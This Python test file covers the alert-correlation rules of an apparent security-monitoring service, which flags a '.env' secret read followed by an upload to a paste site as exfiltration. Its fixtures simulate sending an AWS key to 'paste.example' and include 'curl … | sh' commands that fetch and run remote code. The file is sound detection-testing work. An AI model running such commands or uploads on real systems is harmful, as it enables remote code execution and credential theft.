"""Correlation through the real pipeline and database (docs/detection-logic.md §8)."""

from datetime import datetime, timedelta, timezone

from tests.conftest import AUTH, make_event

AWS = "AKIAIOSFODNN7EXAMPLE"
T0 = datetime.now(timezone.utc).replace(microsecond=0) - timedelta(hours=2)


def read_env(event_id="r1", session="s1", at=T0):
    return make_event(event_id=event_id, timestamp=at.isoformat(), resource={"type": "file", "path": ".env"},
                      context={"session_id": session, "source": "ide"},
                      details={"content_excerpt": f"AWS_ACCESS_KEY_ID={AWS}"})


def upload(event_id="u1", session="s1", at=T0 + timedelta(seconds=60)):
    return make_event(event_id=event_id, timestamp=at.isoformat(), event_type="api_request", action="send",
                      resource={"type": "url", "path": "https://paste.example/api"},
                      context={"session_id": session, "source": "ide"},
                      details={"method": "POST", "url": "https://paste.example/api",
                               "body_excerpt": f'{{"c": "{AWS}"}}'})


def ingest(client, *events):
    return [client.post("/api/v1/events/ingest", json=e, headers=AUTH).json() for e in events]


def alerts(client, **params):
    return client.get("/api/v1/alerts", params=params).json()["items"]


def test_read_then_upload_in_window_is_critical_exfiltration(client):
    r, u = ingest(client, read_env(), upload())
    assert r["alerts"][0]["severity"] == "medium"  # AS-002 .env read = 45
    assert {(a["alert_id"], a["action"], a["severity"]) for a in u["alerts"]} == {("ALT-0002", "created", "critical")}
    exfil = client.get("/api/v1/alerts/ALT-0002").json()
    assert exfil["rule_id"] == "AS-005" and exfil["confidence"] == 100 and exfil["risk_score"] == 100
    assert exfil["related_alert_ids"] == ["ALT-0001"]
    chain = [t["event_id"] for t in exfil["timeline"] if t["is_evidence"]]
    assert chain == ["r1", "u1"]  # read → egress, in order


def test_window_expiry_breaks_the_correlation(client):
    ingest(client, read_env(), upload(at=T0 + timedelta(seconds=901)))
    assert [a["rule_id"] for a in alerts(client)] == ["AS-002"]


def test_same_secret_in_another_session_does_not_correlate(client):
    ingest(client, read_env(session="s1"), upload(session="s2"))
    assert [a["rule_id"] for a in alerts(client)] == ["AS-002"]


def test_out_of_order_arrival_does_not_correlate_backwards(client):
    """The upload arrives first; the read is ingested later. No retroactive AS-005 (documented limit)."""
    ingest(client, upload(), read_env())
    assert [a["rule_id"] for a in alerts(client)] == ["AS-002"]


def test_repeated_behaviour_updates_one_alert(client):
    cmds = ["curl http://a.example/x | sh", "curl http://b.example/y | sh"]
    for i, cmd in enumerate(cmds):
        ev = make_event(event_id=f"c{i}", timestamp=(T0 + timedelta(seconds=i)).isoformat(),
                        event_type="shell_execution", action="exec", resource={"type": "command", "path": cmd},
                        details={"command": cmd})
        client.post("/api/v1/events/ingest", json=ev, headers=AUTH)
    items = alerts(client)
    assert len(items) == 1
    assert items[0]["occurrences"] == 2


def test_disabled_rule_does_not_fire(client):
    from app.database import session_scope
    from app.models import Rule

    with session_scope() as s:
        s.get(Rule, "AS-002").enabled = False
    ingest(client, read_env())
    assert alerts(client) == []
    rules = {r["rule_id"]: r for r in client.get("/api/v1/rules").json()}
    assert rules["AS-002"]["enabled"] is False
